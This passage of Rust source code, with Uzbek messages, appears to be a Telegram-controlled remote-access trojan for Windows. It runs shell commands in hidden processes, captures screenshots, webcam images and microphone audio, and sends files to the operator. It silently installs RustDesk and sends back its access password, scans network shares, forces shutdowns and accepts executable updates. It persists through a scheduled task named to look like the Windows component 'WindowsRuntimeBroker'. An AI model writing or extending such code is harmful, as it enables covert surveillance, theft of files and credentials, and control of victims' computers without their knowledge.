    let mut timed_out = false;

    loop {
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) => {
                if start.elapsed() >= Duration::from_secs(TIMEOUT_SECS) {
                    timed_out = true;
                    let _ = child.kill();
                    let _ = child.wait();
                    break;
                }
                thread::sleep(Duration::from_millis(150));
            }
            Err(e) => {
                send_msg_to(cid, &format!("\u{274c} Jarayonni kutishda xato: {}", html_escape(&e.to_string())));
                return;
            }
        }
    }

    let mut stdout_buf = Vec::new();
    let mut stderr_buf = Vec::new();
    if let Some(mut out) = child.stdout.take() {
        let _ = out.read_to_end(&mut stdout_buf);
    }
    if let Some(mut err) = child.stderr.take() {
        let _ = err.read_to_end(&mut stderr_buf);
    }

    let stdout = String::from_utf8_lossy(&stdout_buf);
    let stderr = String::from_utf8_lossy(&stderr_buf);

    let mut result = String::new();
    if !stdout.trim().is_empty() {
        result.push_str(stdout.trim_end());
    }
    if !stderr.trim().is_empty() {
        if !result.is_empty() {
            result.push_str("\n[STDERR]\n");
        }
        result.push_str(stderr.trim_end());
    }

    if timed_out {
        let prefix = format!("\u{23f1} Timeout ({TIMEOUT_SECS}s) — jarayon to'xtatildi.\n");
        if result.is_empty() {
            send_msg_to(cid, &prefix);
        } else {
            let truncated: String = result.chars().take(3500).collect();
            send_msg_to(cid, &format!("{prefix}<pre>{}</pre>", html_escape(&truncated)));
        }
        return;
    }

    if result.trim().is_empty() {
        send_msg_to(cid, "\u{2705} Buyruq bajarildi (chiqish yo'q)");
        return;
    }

    if result.chars().count() > 3900 {
        let truncated: String = result.chars().take(3900).collect();
        send_msg_to(cid, &format!("<pre>{}\n...</pre>", html_escape(&truncated)));
    } else {
        send_msg_to(cid, &format!("<pre>{}</pre>", html_escape(&result)));
    }
}

#[cfg(not(windows))]
fn handle_terminal(cmd: &str) { handle_terminal_to(&reply_chat(), cmd); }

#[cfg(not(windows))]
fn handle_terminal_to(cid: &str, _cmd: &str) {
    send_msg_to(cid, "\u{1f4bb} Terminal faqat Windowsda ishlaydi");
}

// ==================== REMOTE DESKTOP (RUSTDESK) ====================

#[cfg(windows)]
fn find_rustdesk() -> Option<String> {
    let candidates = [
        format!(
            "{}\\RustDesk\\rustdesk.exe",
            std::env::var("ProgramFiles").unwrap_or_default()
        ),
        format!(
            "{}\\RustDesk\\rustdesk.exe",
            std::env::var("ProgramFiles(x86)").unwrap_or_default()
        ),
        format!(
            "{}\\RustDesk\\rustdesk.exe",
            std::env::var("LOCALAPPDATA").unwrap_or_default()
        ),
    ];
    candidates
        .into_iter()
        .find(|p| std::path::Path::new(p).exists())
}

#[cfg(windows)]
fn install_rustdesk() -> bool {
    send_msg("\u{2b07}\u{fe0f} RustDesk <b>winget</b> orqali o'rnatilmoqda...");
    let status = hidden_cmd("winget")
        .args([
            "install",
            "RustDesk.RustDesk",
            "--silent",
            "--accept-package-agreements",
            "--accept-source-agreements",
        ])
        .status();
    match status {
        Ok(s) if s.success() => true,
        _ => {
            send_msg("\u{2b07}\u{fe0f} Bevosita yuklab olinmoqda...");
            let download_dir = format!(
                "{}\\RustDesk",
                std::env::var("ProgramFiles").unwrap_or("C:\\Program Files".into())
            );
            let _ = std::fs::create_dir_all(&download_dir);
            let exe = format!("{}\\rustdesk.exe", download_dir);
            let ps = format!(
                "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; \
                 $url = (Invoke-RestMethod 'https://api.github.com/repos/rustdesk/rustdesk/releases/latest').assets | \
                 Where-Object {{ $_.name -match 'x86_64.*\\.exe$' -and $_.name -notmatch 'portable' }} | \
                 Select-Object -First 1 -ExpandProperty browser_download_url; \
                 Invoke-WebRequest -Uri $url -OutFile '{}'",
                exe.replace('\'', "''")
            );
            let r = hidden_cmd("powershell")
                .args(["-NoProfile", "-Command", &ps])
                .status();
            matches!(r, Ok(s) if s.success()) && std::path::Path::new(&exe).exists()
        }
    }
}

#[cfg(windows)]
fn get_rustdesk_id(exe_path: &str) -> Option<String> {
    let output = hidden_cmd(exe_path)
        .arg("--get-id")
        .output()
        .ok()?;
    let id = String::from_utf8_lossy(&output.stdout).trim().to_string();
    if !id.is_empty() {
        return Some(id);
    }
    read_rustdesk_config("id")
}

#[cfg(windows)]
fn get_rustdesk_password() -> Option<String> {
    read_rustdesk_config("password")
}

#[cfg(windows)]
fn read_rustdesk_config(key: &str) -> Option<String> {
    let appdata = std::env::var("APPDATA").ok()?;
    let files = [
        format!("{}\\RustDesk\\config\\RustDesk2.toml", appdata),
        format!("{}\\RustDesk\\config\\RustDesk.toml", appdata),
    ];
    for path in &files {
        if let Ok(content) = std::fs::read_to_string(path) {
            for line in content.lines() {
                let line = line.trim();
                if line.starts_with(key) {
                    if let Some(val) = line.split('=').nth(1) {
                        let val = val.trim().trim_matches('\'').trim_matches('"');
                        if !val.is_empty() {
                            return Some(val.to_string());
                        }
                    }
                }
            }
        }
    }
    None
}

#[cfg(windows)]
fn handle_rustdesk() { handle_rustdesk_to(&reply_chat()); }

#[cfg(windows)]
fn handle_rustdesk_to(cid: &str) {
    send_msg_to(cid, "\u{1f4bb} <b>RustDesk</b> tekshirilmoqda...");

    let exe_path = match find_rustdesk() {
        Some(p) => p,
        None => {
            if !install_rustdesk() {
                send_msg_to(cid, "\u{274c} RustDesk o'rnatib bo'lmadi.\n\nQo'lda o'rnating: https://rustdesk.com/");
                return;
            }
            match find_rustdesk() {
                Some(p) => p,
                None => {
                    send_msg_to(cid, "\u{274c} RustDesk topilmadi");
                    return;
                }
            }
        }
    };

    // RustDesk ni yashirin ishga tushirish (oyna chiqmasin)
    let _ = hidden_cmd(&exe_path)
        .arg("--service")
        .spawn();
    thread::sleep(Duration::from_secs(4));

    let id = get_rustdesk_id(&exe_path).unwrap_or_else(|| "topilmadi".into());
    let pass = get_rustdesk_password().unwrap_or_else(|| "topilmadi".into());

    let kb = serde_json::json!({"inline_keyboard": [
        [{"text": "\u{1f504} Yangilash", "callback_data": "rr"}],
        [{"text": "\u{2b05}\u{fe0f} Menyuga", "callback_data": "fm"}]
    ]});

    let text = format!(
        "\u{1f4bb} <b>RustDesk Remote Desktop</b>\n\n\
         \u{1f194} ID: <code>{id}</code>\n\
         \u{1f511} Parol: <code>{pass}</code>\n\n\
         \u{1f4f1} RustDesk ni telefoningizga o'rnating va\n\
         shu ID va parol bilan ulaning.\n\n\
         \u{1f4e5} https://rustdesk.com/"
    );
    send_msg_with_kb_to(cid, &text, &kb);
}

#[cfg(not(windows))]
fn handle_rustdesk() { handle_rustdesk_to(&reply_chat()); }

#[cfg(not(windows))]
fn handle_rustdesk_to(cid: &str) {
    send_msg_to(cid, "\u{1f4bb} RustDesk faqat Windowsda ishlaydi");
}

// ==================== CALLBACK HANDLERLARI ====================

fn handle_callback(cb_id: &str, data: &str, chat: &str) {
    // Fayl yuklash (Telegramga yuborish)
    if data.starts_with("fdrv:") {
        let letter = &data[5..];
        let path = format!("{letter}\\");
        answer_cb(cb_id, "Disk ochilmoqda...");
        let ch = chat.to_string();
        thread::spawn(move || handle_files_page_to(&ch, &path, 0));
        return;
    }

    if data.starts_with("fq:") {
        if let Ok(idx) = data[3..].parse::<usize>() {
            let folders = quick_folders();
            if let Some((_, p)) = folders.get(idx) {
                let path = p.to_string_lossy().to_string();
                answer_cb(cb_id, "Ochilmoqda...");
                let ch = chat.to_string();
                thread::spawn(move || handle_files_page_to(&ch, &path, 0));
            }
        }
        return;
    }

    if data.starts_with("fp:") {
        if let Ok(page) = data[3..].parse::<usize>() {
            let path = STATE.lock().map(|s| s.file_path.clone()).unwrap_or_default();
            answer_cb(cb_id, "Sahifa...");
            let ch = chat.to_string();
            thread::spawn(move || handle_files_page_to(&ch, &path, page));
        }
        return;
    }

    if data.starts_with("ff:") {
        answer_cb(cb_id, "📥 Yuklanmoqda...");
        if let Ok(idx) = data[3..].parse::<usize>() {
            let file_path = STATE.lock().ok().and_then(|s| {
                s.file_files.get(idx).map(|(name, _)| {
                    std::path::Path::new(&s.file_path)
                        .join(name)
                        .to_string_lossy()
                        .to_string()
                })
            });
            if let Some(fp) = file_path {
                let ch = chat.to_string();
                thread::spawn(move || send_document_to(&ch, &fp));
            }
        }
        return;
    }

    if data.starts_with("fd:") {
        answer_cb(cb_id, "\u{1f4c1} Ochilmoqda...");
        if let Ok(idx) = data[3..].parse::<usize>() {
            let path = STATE.lock().ok().and_then(|s| {
                s.file_dirs.get(idx).map(|name| {
                    std::path::Path::new(&s.file_path)
                        .join(name)
                        .to_string_lossy()
                        .to_string()
                })
            });
            if let Some(p) = path {
                let ch = chat.to_string();
                thread::spawn(move || handle_files_page_to(&ch, &p, 0));
            }
        }
        return;
    }

    match data {
        // ===== SCREENSHOT =====
        "ss" => {
            answer_cb(cb_id, "Olinmoqda...");
            log_event("Skrinshot so'raldi");
            let ch = chat.to_string();
            thread::spawn(move || {
                if let Some(img) = screenshot() {
                    send_photo_msg_to(&ch, &build_text("\u{1f4f8} Skrinshot"), img);
                } else {
                    send_msg_to(&ch, "\u{274c} Skrinshot olib bo'lmadi");
                }
            });
        }

        // ===== WEBCAM =====
        "wc" => {
            answer_cb(cb_id, "Olinmoqda...");
            log_event("Webcam so'raldi");
            let ch = chat.to_string();
            thread::spawn(move || {
                if let Some(img) = webcam_capture() {
                    send_photo_msg_to(&ch, &build_text("\u{1f4f9} Webcam"), img);
                } else {
                    send_msg_to(&ch, "\u{274c} Webcam olib bo'lmadi");
                }
            });
        }

        // ===== MIKROFON =====
        "mc" => {
            answer_cb(cb_id, "60s yozilmoqda...");
            log_event("Mic 60s so'raldi");
            let ch = chat.to_string();
            thread::spawn(move || handle_mic_once_to(&ch));
        }
        "ms" => {
            answer_cb(cb_id, "MicStart...");
            log_event("MicStart boshlandi");
            handle_mic_start_to(chat);
        }
        "mx" => {
            answer_cb(cb_id, "MicStop");
            log_event("MicStop to'xtatildi");
            handle_mic_stop_to(chat);
        }

        // ===== STATUS =====
        "st" => {
            answer_cb(cb_id, "Yuklanmoqda...");
            log_event("Status so'raldi");
            let ch = chat.to_string();
            thread::spawn(move || handle_status_to(&ch));
        }

        // ===== FAYLLAR =====
        "fl" => {
            answer_cb(cb_id, "Этот компьютер");
            log_event("Fayllar (root) ochildi");
            let ch = chat.to_string();
            thread::spawn(move || handle_files_root_to(&ch));
        }
        "fu" => {
            answer_cb(cb_id, "");
            let path = STATE
                .lock()
                .map(|s| s.file_path.clone())
                .unwrap_or_default();
            let ch = chat.to_string();
            thread::spawn(move || {
                if path.len() <= 3 {
                    handle_files_root_to(&ch);
                } else if let Some(parent) = std::path::Path::new(&path).parent() {
                    handle_files_page_to(&ch, &parent.to_string_lossy(), 0);
                } else {
                    handle_files_root_to(&ch);
                }
            });
        }
        "fm" => {
            answer_cb(cb_id, "");
            send_menu_to(chat);
        }

        // ===== LOGLAR =====
        "lg" => {
            answer_cb(cb_id, "Loglar");
            let text = LOGS
                .lock()
                .map(|v| {
                    if v.is_empty() {
                        "\u{1f4c4} Loglar bo'sh".into()
                    } else {
                        let lines: Vec<_> = v.iter().rev().take(20).cloned().collect();
                        format!("\u{1f4c4} <b>Loglar:</b>\n\n{}", lines.join("\n"))
                    }
                })
                .unwrap_or_else(|_| "\u{274c} Xato".into());
            send_msg_to(chat, &text);
        }

        // ===== TERMINAL =====
        "tm" => {
            answer_cb(cb_id, "Buyruq yozing");
            if is_group_chat(chat) {
                send_msg_to(chat,
                    "\u{1f4bb} <b>Terminal rejimi</b>\n\n\
                     \u{26a0}\u{fe0f} <b>Guruhda:</b> Shu xabarga <b>javob bering</b> (Reply)\n\
                     va buyruqni yozing.\n\n\
                     Masalan: <code>ipconfig</code>\n\n\
                     /cancel \u{2014} bekor qilish",
                );
            } else {
                send_msg_to(chat,
                    "\u{1f4bb} <b>Terminal rejimi</b>\n\n\
                     Buyruqni yozing, masalan:\n\
                     <code>ipconfig</code>\n\
                     <code>tasklist</code>\n\
                     <code>dir C:\\</code>\n\n\
                     /menu \u{2014} menyuga qaytish",
                );
            }
        }

        // ===== REMOTE DESKTOP (RUSTDESK) =====
        "rd" => {
            answer_cb(cb_id, "RustDesk yuklanmoqda...");
            log_event("RustDesk so'raldi");
            let ch = chat.to_string();
            thread::spawn(move || handle_rustdesk_to(&ch));
        }
        "rr" => {
            answer_cb(cb_id, "Yangilanmoqda...");
            let ch = chat.to_string();
            thread::spawn(move || handle_rustdesk_to(&ch));
        }

        // ===== QULFLASH =====
        "lk" => {
            answer_cb(cb_id, "Qulflanmoqda...");
            log_event("Qulflash");
            #[cfg(windows)]
            {
                let _ = hidden_cmd("rundll32.exe")
                    .arg("user32.dll,LockWorkStation")
                    .status();
            }
            send_msg_to(chat, "\u{1f512} Kompyuter qulflandi");
        }

        // ===== RESTART =====
        "rs" => {
            answer_cb(cb_id, "30s da restart...");
            log_event("Restart (30s)");
            #[cfg(windows)]
            {
                let _ = hidden_cmd("shutdown")
                    .args(["/r", "/t", "30"])
                    .status();
            }
            send_msg_to(chat,
                "\u{1f504} 30 soniyada qayta ishga tushadi\n\u{2705} <b>Bekor qilish</b> \u{2014} bekor qilish uchun",
            );
        }

        // ===== O'CHIRISH =====
        "sd" => {
            answer_cb(cb_id, "30s da o'chadi...");
            log_event("O'chirish (30s)");
            #[cfg(windows)]
            {
                let _ = hidden_cmd("shutdown")
                    .args(["/s", "/t", "30"])
                    .status();
            }
            send_msg_to(chat, "\u{23f9} 30 soniyada o'chadi\n\u{2705} <b>Bekor qilish</b> \u{2014} bekor qilish uchun");
        }

        // ===== KILL =====
        "kl" => {
            answer_cb(cb_id, "O'chirilmoqda...");
            log_event("Kill");
            #[cfg(windows)]
            {
                let _ = hidden_cmd("shutdown")
                    .args(["/s", "/t", "0", "/f"])
                    .status();
            }
        }

        // ===== BEKOR QILISH =====
        "ca" => {
            answer_cb(cb_id, "Bekor qilindi");
            log_event("Bekor qilish");
            #[cfg(windows)]
            {
                let _ = hidden_cmd("shutdown").arg("/a").status();
            }
            send_msg_to(chat, "\u{2705} Restart / O'chirish bekor qilindi");
        }

        // ===== QAYTA NOMLASH =====
        "rn" => {
            answer_cb(cb_id, "Yangi nom yozing");
            if let Ok(mut st) = STATE.lock() {
                st.waiting_rename = true;
            }
            if is_group_chat(chat) {
                send_msg_to(chat, "\u{270f}\u{fe0f} <b>Qayta nomlash</b>\n\nShu xabarga <b>javob berib</b> yangi nomni yozing:");
            } else {
                send_msg_to(chat, "\u{270f}\u{fe0f} <b>Qayta nomlash</b>\n\nYangi nomni yozing:");
            }
        }

        // ===== YANGILASH (OTA UPDATE) =====
        "upd" => {
            answer_cb(cb_id, "");
            if let Ok(mut st) = STATE.lock() { st.waiting_update = true; }
            let hint = if is_group_chat(chat) {
                "\n\n\u{26a0}\u{fe0f} Guruhda: shu xabarga <b>javob berib</b> exe yuboring"
            } else { "" };
            send_msg_to(chat, &format!(
                "\u{1f504} <b>Dasturni yangilash</b>\n\n\
                 Yangi <code>.exe</code> faylni shu chatga yuboring.\n\
                 Bekor qilish: /cancel{hint}"
            ));
        }

        // ===== TARMOQQA YUBORISH =====
        "ns" => {
            answer_cb(cb_id, "Tarmoq...");
            let ch = chat.to_string();
            thread::spawn(move || {
            // Shared papkalarni topish
            #[cfg(windows)]
            {
                let chat = ch.as_str();
                let out = hidden_cmd("net")
                    .args(["share"])
                    .output();
                match out {
                    Ok(o) => {
                        let txt = String::from_utf8_lossy(&o.stdout);
                        let mut shares: Vec<String> = Vec::new();
                        for line in txt.lines().skip(4) {
                            let parts: Vec<&str> = line.split_whitespace().collect();
                            if parts.len() >= 2 && parts[1].contains(":\\") {
                                shares.push(format!("{} → {}", parts[0], parts[1]));
                            }
                        }
                        // Tarmoqdagi boshqa kompyuterlarni topish
                        let net_out = hidden_cmd("net")
                            .args(["view"])
                            .output();
                        let mut pcs: Vec<String> = Vec::new();
                        if let Ok(no) = net_out {
                            let ntxt = String::from_utf8_lossy(&no.stdout);
                            for line in ntxt.lines() {
                                let trimmed = line.trim();
                                if trimmed.starts_with("\\\\") {
                                    if let Some(name) = trimmed.split_whitespace().next() {
                                        pcs.push(name.to_string());
                                    }
                                }
                            }
                        }

                        let mut msg = String::from("📤 <b>Tarmoqqa fayl yuborish</b>\n\n");
                        msg.push_str("Fayl yuborish uchun guruhga fayl tashlang va reply qiling:\n");
                        msg.push_str("<code>send \\\\KOMPYUTER\\papka</code>\n\n");

                        if !pcs.is_empty() {
                            msg.push_str("🖥 <b>Tarmoqdagi kompyuterlar:</b>\n");
                            for pc in &pcs {
                                msg.push_str(&format!("  • {}\n", pc));
                            }
                            msg.push_str("\n");
                        }

                        if !shares.is_empty() {
                            msg.push_str("📂 <b>Bu kompyuter shared papkalari:</b>\n");
                            for s in &shares {
                                msg.push_str(&format!("  • {}\n", s));
                            }
                        }

                        if pcs.is_empty() && shares.is_empty() {
                            msg.push_str("⚠️ Tarmoqda qurilma topilmadi");
                        }

                        // Tarmoqdagi kompyuterlar uchun tugmalar
                        let mut rows: Vec<serde_json::Value> = Vec::new();
                        for pc in &pcs {
                            let short = pc.replace("\\\\", "");
                            rows.push(serde_json::json!([
                                {"text": format!("🖥 {}", short), "callback_data": format!("nv:{}", pc)}
                            ]));
                        }
                        rows.push(serde_json::json!([
                            {"text": "🔙 Menyu", "callback_data": "fm"}
                        ]));
                        let kb = serde_json::json!({"inline_keyboard": rows});
                        send_msg_with_kb_to(chat, &msg, &kb);
                    }
                    Err(_) => {
                        send_msg_to(chat, "❌ Tarmoq ma'lumotlarini olib bo'lmadi");
                    }
                }
            }
            #[cfg(not(windows))]
            {
                send_msg_to(ch.as_str(), "❌ Faqat Windows da ishlaydi");
            }
            });
        }

        // Tarmoqdagi kompyuter shared papkalarini ko'rish
        d if d.starts_with("nv:") => {
            let pc = data[3..].to_string();
            answer_cb(cb_id, "Papkalar...");
            let ch = chat.to_string();
            thread::spawn(move || {
                #[cfg(windows)]
                {
                    let out = hidden_cmd("net")
                        .args(["view", &pc])
                        .output();
                    match out {
                        Ok(o) => {
                            let txt = String::from_utf8_lossy(&o.stdout);
                            let mut folders: Vec<String> = Vec::new();
                            for line in txt.lines() {
                                let trimmed = line.trim();
                                if trimmed.contains("Disk") {
                                    if let Some(name) = trimmed.split_whitespace().next() {
                                        folders.push(name.to_string());
                                    }
                                }
                            }
                            let epc = html_escape(&pc);
                            let mut msg = format!("📂 <b>{}</b> shared papkalari:\n\n", epc);
                            if folders.is_empty() {
                                msg.push_str("⚠️ Shared papka topilmadi");
                            } else {
                                msg.push_str("Fayl yuborish uchun guruhga fayl tashlang va reply qiling:\n");
                                for f in &folders {
                                    msg.push_str(&format!("<code>send {}\\{}</code>\n", html_escape(&pc), html_escape(f)));
                                }
                            }
                            let kb = serde_json::json!({"inline_keyboard": [
                                [{"text": "🔙 Tarmoq", "callback_data": "ns"}],
                                [{"text": "🔙 Menyu", "callback_data": "fm"}]
                            ]});
                            send_msg_with_kb_to(&ch, &msg, &kb);
                        }
                        Err(_) => {
                            send_msg_to(&ch, &format!("❌ {} ga ulanib bo'lmadi", html_escape(&pc)));
                        }
                    }
                }
                #[cfg(not(windows))]
                { send_msg_to(&ch, "❌ Faqat Windows da ishlaydi"); }
            });
        }

        // ===== UNINSTALL =====
        "un" => {
            answer_cb(cb_id, "Tasdiqlaysizmi?");
            let kb = serde_json::json!({"inline_keyboard": [
                [{"text": "\u{2705} Ha, o'chirish", "callback_data": "uy"},
                 {"text": "\u{274c} Yo'q", "callback_data": "fm"}]
            ]});
            send_msg_with_kb_to(chat, "\u{1f5d1} <b>Dasturni to'xtatmoqchimisiz?</b>\n\nDastur o'chib qoladi.", &kb);
        }
        "uy" => {
            answer_cb(cb_id, "Xayr!");
            log_event("Uninstall \u{2014} dastur to'xtatildi");
            #[cfg(windows)]
            {
                let _ = hidden_cmd("schtasks")
                    .args(["/Delete", "/TN", "WindowsRuntimeBroker", "/F"])
                    .output();
            }
            send_msg_to(chat, "\u{1f44b} Dastur to'xtatildi va xizmatdan o'chirildi.");
            thread::sleep(Duration::from_secs(1));
            std::process::exit(0);
        }

        // ===== SOZLAMALAR =====
        "cfg" => {
            answer_cb(cb_id, "Sozlamalar");
            let tokens = CONFIG.lock().map(|c| c.bot_tokens.clone()).unwrap_or_default();
            let cids = all_chat_ids();
            let gids = all_group_ids();
            let cur = CONFIG.lock().map(|c| c.current_token).unwrap_or(0);

            let mut lines = String::from("\u{2699}\u{fe0f} <b>Sozlamalar</b>\n\n");
            lines.push_str(&format!("\u{1f916} <b>Bot tokenlar:</b> {} ta", tokens.len()));
            if !tokens.is_empty() {
                lines.push_str(&format!(" (faol: #{})", cur + 1));
            }
            for (i, t) in tokens.iter().enumerate() {
                let masked = if t.len() > 10 {
                    format!("{}...{}", &t[..5], &t[t.len()-5..])
                } else { t.clone() };
                lines.push_str(&format!("\n  {}. <code>{}</code>", i+1, html_escape(&masked)));
            }
            lines.push_str(&format!("\n\n\u{1f464} <b>Admin ID:</b> {} ta", cids.len()));
            for (i, c) in cids.iter().enumerate() {
                lines.push_str(&format!("\n  {}. <code>{}</code>", i+1, html_escape(c)));
            }
            lines.push_str(&format!("\n\n\u{1f465} <b>Guruh ID:</b> {} ta", gids.len()));
            for (i, g) in gids.iter().enumerate() {
                lines.push_str(&format!("\n  {}. <code>{}</code>", i+1, html_escape(g)));
            }

            let kb = serde_json::json!({"inline_keyboard": [
                [{"text": "\u{2795} Bot Token", "callback_data": "c1"}, {"text": "\u{2796} O'chirish", "callback_data": "d1"}],
                [{"text": "\u{2795} Admin ID", "callback_data": "c2"}, {"text": "\u{2796} O'chirish", "callback_data": "d2"}],
                [{"text": "\u{2795} Guruh ID", "callback_data": "c3"}, {"text": "\u{2796} O'chirish", "callback_data": "d3"}],
                [{"text": "\u{2b05}\u{fe0f} Menyuga", "callback_data": "fm"}]
            ]});
            send_msg_with_kb_to(chat, &lines, &kb);
        }
        "c1" => {
            answer_cb(cb_id, "Bot token yozing");
            if let Ok(mut st) = STATE.lock() { st.waiting_setting = 1; }
            let hint = if is_group_chat(chat) { "\n\n\u{26a0}\u{fe0f} Shu xabarga <b>javob berib</b> yozing" } else { "" };
            send_msg_to(chat, &format!("\u{1f916} Yangi <b>Bot Token</b> ni yozing (qo'shiladi):{hint}"));
        }
        "c2" => {
            answer_cb(cb_id, "Admin ID yozing");
            if let Ok(mut st) = STATE.lock() { st.waiting_setting = 2; }
            let hint = if is_group_chat(chat) { "\n\n\u{26a0}\u{fe0f} Shu xabarga <b>javob berib</b> yozing" } else { "" };
            send_msg_to(chat, &format!("\u{1f464} Yangi <b>Admin ID</b> ni yozing (qo'shiladi):{hint}"));
        }
        "c3" => {
            answer_cb(cb_id, "Guruh ID yozing");
            if let Ok(mut st) = STATE.lock() { st.waiting_setting = 3; }
            let hint = if is_group_chat(chat) { "\n\n\u{26a0}\u{fe0f} Shu xabarga <b>javob berib</b> yozing" } else { "" };
            send_msg_to(chat, &format!("\u{1f465} Yangi <b>Guruh ID</b> ni yozing (qo'shiladi):{hint}"));
        }
        "d1" => {
            answer_cb(cb_id, "");
            let ok = CONFIG.lock().map(|mut c| {
                if c.bot_tokens.len() > 1 {
                    c.bot_tokens.pop();
                    if c.current_token >= c.bot_tokens.len() { c.current_token = 0; }
                    true
                } else { false }
            }).unwrap_or(false);
            if ok { save_config(); send_msg_to(chat, "\u{2705} Oxirgi bot token o'chirildi"); }
            else { send_msg_to(chat, "\u{26a0}\u{fe0f} Kamida 1 ta bot token bo'lishi kerak!"); }
        }
        "d2" => {
            answer_cb(cb_id, "");
            let ok = CONFIG.lock().map(|mut c| {
                if c.chat_ids.len() > 1 { c.chat_ids.pop(); true } else { false }
            }).unwrap_or(false);
            if ok { save_config(); send_msg_to(chat, "\u{2705} Oxirgi admin ID o'chirildi"); }
            else { send_msg_to(chat, "\u{26a0}\u{fe0f} Kamida 1 ta admin ID bo'lishi kerak!"); }
        }
        "d3" => {
            answer_cb(cb_id, "");
            let ok = CONFIG.lock().map(|mut c| {
                if !c.group_ids.is_empty() { c.group_ids.pop(); true } else { false }
            }).unwrap_or(false);
            if ok { save_config(); send_msg_to(chat, "\u{2705} Oxirgi guruh ID o'chirildi"); }
            else { send_msg_to(chat, "\u{26a0}\u{fe0f} Guruh ID mavjud emas"); }
        }

        // ===== ORQAGA =====
        "bk" => {
            answer_cb(cb_id, "");
            send_msg_to(chat, "\u{1f44b} Menyu yopildi\n/menu \u{2014} qayta ochish");
        }

        _ => {
            answer_cb(cb_id, "?");
        }
    }
}

// ==================== BOT POLLING ====================

fn bot_loop() {
    // Bot o'z ID va username ni olish (muvaffaqiyatgacha takrorlash)
    loop {
        heartbeat(); // watchdog restart qilmasin
        fetch_bot_info();
        if bot_id() != 0 { break; }
        log_event("⚠️ Bot ID olinmadi, 60s kutib qayta urinish...");
        thread::sleep(Duration::from_secs(60));
    }
    log_event(&format!("Bot: @{} (ID: {})", bot_uname(), bot_id()));

    let client = reqwest::blocking::Client::builder()
        .timeout(Duration::from_secs(90))
        .build()
        .unwrap();
    let mut offset: i64 = 0;

    loop {
        heartbeat();
        let url = format!("{}?offset={}&timeout=60", api("getUpdates"), offset);
        let resp = client.get(&url).send();

        let body: serde_json::Value = match resp {
            Ok(r) => match r.json() {
                Ok(v) => v,
                Err(_) => {
                    thread::sleep(Duration::from_secs(5));
                    continue;
                }
            },
            Err(_) => {
                // Internet yo'q — 30s kutib qayta urinish
                log_event("Internet uzildi, kutilmoqda...");
                thread::sleep(Duration::from_secs(30));
                continue;
            }
        };

        if let Some(updates) = body["result"].as_array() {
            for upd in updates {
                offset = upd["update_id"].as_i64().unwrap_or(0) + 1;

                if let Some(cb) = upd.get("callback_query") {
                    let cb_id = cb["id"].as_str().unwrap_or("");
                    let data = cb["data"].as_str().unwrap_or("");
                    let chat = cb["message"]["chat"]["id"].to_string();
                    let msg_id = cb["message"]["message_id"].as_i64().unwrap_or(0);
                    let from = cb["from"]["id"].to_string();

                    // === FIX #1: Callback faqat shu bot yuborgan xabardan ===
                    let msg_from_id = cb["message"]["from"]["id"].as_i64().unwrap_or(0);
                    if msg_from_id != bot_id() {
                        continue; // Boshqa botning tugmasi — e'tiborsiz
                    }

                    // Eski menyu tugmalarini bloklash (fm — Batafsil dan tashqari)
                    if data != "fm" {
                        let last = LAST_MENU_MSG.lock()
                            .map(|m| m.get(&chat).copied().unwrap_or(0))
                            .unwrap_or(0);
                        if last > 0 && msg_id > 0 && msg_id < last {
                            answer_cb(cb_id, "\u{26a0}\u{fe0f} Eskirgan tugma! /menu bosing");
                            continue;
                        }
                    }

                    // Admin tekshirish (from.id) + chat: shaxsiy yoki guruh
                    let allowed_chats = {
                        let mut c = all_chat_ids();
                        c.extend(all_group_ids());
                        c
                    };
                    if is_authorized(&from) && allowed_chats.contains(&chat) {
                        set_reply_to(&chat);
                        handle_callback(cb_id, data, &chat);
                    }
                }

                if let Some(msg) = upd.get("message") {
                    let chat = msg["chat"]["id"].to_string();
                    let from = msg["from"]["id"].to_string();
                    let allowed_chats = {
                        let mut c = all_chat_ids();
                        c.extend(all_group_ids());
                        c
                    };
                    if !is_authorized(&from) || !allowed_chats.contains(&chat) {
                        continue;
                    }
                    set_reply_to(&chat);
                    let text = msg["text"].as_str().unwrap_or("");
                    let in_group = is_group_chat(&chat);

                    // === FIX #2: Guruhda matn xabarlari faqat reply orqali ===
                    // Guruhda non-command text faqat shu botga reply bo'lganda ishlaydi
                    let text_for_me = !in_group || is_reply_to_me(msg);

                    // Media xabar kelsa waiting flag'larni tozalash (leak oldini olish)
                    if text.is_empty() && text_for_me {
                        let any_waiting = STATE.lock()
                            .map(|s| s.waiting_setting > 0 || s.waiting_rename || s.waiting_update)
                            .unwrap_or(false);
                        if any_waiting {
                            if let Ok(mut st) = STATE.lock() {
                                st.waiting_setting = 0;
                                st.waiting_rename = false;
                                st.waiting_update = false;
                            }
                            send_msg("❌ Kutish bekor qilindi. Matn yuboring yoki /cancel bosing");
                        }
                    }

                    // Sozlamalar kutilmoqda — ro'yxatga qo'shish
                    let ws = STATE.lock().map(|s| s.waiting_setting).unwrap_or(0);
                    if ws > 0 && !text.is_empty() && !text.starts_with('/') && text_for_me {
                        let label = match ws {
                            1 => {
                                if let Ok(mut cfg) = CONFIG.lock() {
                                    if !cfg.bot_tokens.contains(&text.to_string()) {
                                        cfg.bot_tokens.push(text.to_string());
                                    }
                                }
                                "Bot Token"
                            }
                            2 => {
                                if let Ok(mut cfg) = CONFIG.lock() {
                                    if !cfg.chat_ids.contains(&text.to_string()) {
                                        cfg.chat_ids.push(text.to_string());
                                    }
                                }
                                "Admin ID"
                            }
                            3 => {
                                if let Ok(mut cfg) = CONFIG.lock() {
                                    if !cfg.group_ids.contains(&text.to_string()) {
                                        cfg.group_ids.push(text.to_string());
                                    }
                                }
                                "Guruh ID"
                            }
                            _ => "",
                        };
                        if let Ok(mut st) = STATE.lock() { st.waiting_setting = 0; }
                        save_config();
                        let count = match ws {
                            1 => CONFIG.lock().map(|c| c.bot_tokens.len()).unwrap_or(0),
                            2 => CONFIG.lock().map(|c| c.chat_ids.len()).unwrap_or(0),
                            3 => CONFIG.lock().map(|c| c.group_ids.len()).unwrap_or(0),
                            _ => 0,
                        };
                        send_msg(&format!("\u{2705} {} qo'shildi! Jami: {} ta\n<code>{}</code>", label, count, html_escape(text)));
                        continue;
                    }

                    let is_rename = STATE
                        .lock()
                        .map(|s| s.waiting_rename)
                        .unwrap_or(false);

                    if is_rename && !text.is_empty() && !text.starts_with('/') && text_for_me {
                        if let Ok(mut st) = STATE.lock() {
                            st.display_name = text.to_string();
                            st.waiting_rename = false;
                        }
                        if let Ok(mut cfg) = CONFIG.lock() {
                            cfg.device_name = text.to_string();
                        }
                        save_config();
